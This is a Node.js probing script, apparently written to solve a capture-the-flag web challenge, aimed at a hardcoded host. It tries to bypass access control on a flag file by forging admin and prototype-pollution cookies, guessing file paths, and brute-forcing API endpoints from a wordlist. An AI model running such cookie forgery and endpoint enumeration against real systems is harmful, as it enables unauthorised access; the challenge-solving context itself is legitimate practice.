import http from 'node:http';

const HOST = '110.42.47.164';
const P = 32073;

function call(port, path, { method = 'GET', body = null, cookie = null, headers = {} } = {}) {
  return new Promise((resolve) => {
    const h = { ...headers };
    if (body) { h['Content-Type'] = 'application/json'; h['Content-Length'] = Buffer.byteLength(body); }
    if (cookie) h['Cookie'] = cookie;
    const r = http.request({ host: HOST, port, path, method, headers: h, timeout: 6000 }, (res) => {
      let d = '';
      res.setEncoding('utf8');
      res.on('data', (c) => (d += c));
      res.on('end', () => resolve({ status: res.statusCode, text: d, headers: res.headers }));
    });
    r.on('timeout', () => { r.destroy(); resolve({ status: 'to', text: '' }); });
    r.on('error', (e) => resolve({ status: 'err' + e.code, text: '' }));
    if (body) r.write(body);
    r.end();
  });
}

const KEY = '/cos/blog-assets-1250000000/flag-part2.txt';

console.log('=== 1. sid cookie = reserved username ===');
const names = ['admin', 'administrator', 'root', 'coinsheep', 'isctf', 'owner', 'webmaster', 'master',
  '__proto__', 'constructor', 'prototype', 'toString', 'valueOf', 'hasOwnProperty', 'site_admin',
  encodeURIComponent('站主'), 'zhanzhu', 'admin:admin'];
for (const n of names) {
  const r = await call(P, KEY, { cookie: 'sid=' + n });
  const r2 = await call(P, '/api/me', { cookie: 'sid=' + n });
  console.log(`  sid=${n}`.padEnd(34), 'cos=' + r.status, r.text.length, '| me=' + r2.status, r2.text.slice(0, 42));
}

console.log('\n=== 2. cookie combos with reserved names ===');
const combos = [
  'role=admin; username=admin',
  'username=admin',
  'user=admin; role=admin',
  'sid=admin; uid=admin',
  'name=admin',
  'account=admin',
  'sid=admin; sid=admin',
  'session=admin; sid=admin',
];
for (const c of combos) {
  const r = await call(P, KEY, { cookie: c });
  console.log('  ' + c.padEnd(40), 'cos=' + r.status, r.text.length);
}

console.log('\n=== 3. static guesses for flag-part2 ===');
const staticPaths = ['/flag-part2.txt', '/blog-assets-1250000000/flag-part2.txt', '/assets/flag-part2.txt',
  '/static/flag-part2.txt', '/cos/flag-part2.txt', '/flag2.txt', '/flag-part1.txt', '/part2.txt',
  '/files/flag-part2.txt', '/data/flag-part2.txt', '/public/flag-part2.txt', '/uploads/flag-part2.txt'];
for (const p of staticPaths) {
  const r = await call(P, p);
  console.log('  ' + p.padEnd(48), r.status, r.text.length, r.text.slice(0, 40).replace(/\n/g, ' '));
}

console.log('\n=== 4. extra api wordlist ===');
const words = ['admin', 'administrator', 'manage', 'management', 'console', 'panel', 'dashboard', 'flag',
  'flags', 'cos', 'cosproxy', 'bucket', 'buckets', 'object', 'objects', 'file', 'files', 'download',
  'upload', 'grant', 'role', 'roles', 'permission', 'permissions', 'privilege', 'promote', 'elevate',
  'sudo', 'auth', 'authorize', 'token', 'tokens', 'session', 'sessions', 'user', 'users', 'me', 'whoami',
  'profile', 'account', 'accounts', 'config', 'configs', 'setting', 'settings', 'env', 'debug', 'test',
  'health', 'status', 'info', 'version', 'metrics', 'logs', 'log', 'audit', 'internal', 'private',
  'secret', 'secrets', 'key', 'keys', 'sign', 'signature', 'presign', 'policy', 'acl', 'access',
  'storage', 'bucketlist', 'list', 'search', 'query', 'sql', 'exec', 'run', 'cmd', 'shell', 'template',
  'render', 'eval', 'import', 'export', 'backup', 'restore', 'reset', 'init', 'setup', 'install',
  'posts', 'post', 'blog', 'blogs', 'note', 'notes', 'comment', 'comments', 'feed', 'rss', 'sitemap',
  'robots', 'static', 'assets', 'public', 'media', 'image', 'images', 'upload2', 'remote', 'fetch',
  'proxy', 'forward', 'redirect', 'callback', 'webhook', 'notify', 'report', 'stats', 'counter'];
let hits = [];
for (const w of words) {
  for (const pre of ['/api/', '/api/v1/', '/v1/', '/']) {
    const r = await call(P, pre + w);
    if (r.status !== 404 && r.status !== 405) hits.push(`${pre}${w} -> ${r.status} ${r.text.slice(0, 60).replace(/\n/g, ' ')}`);
  }
}
console.log('  hits:', hits.length ? '\n    ' + hits.join('\n    ') : '(none)');
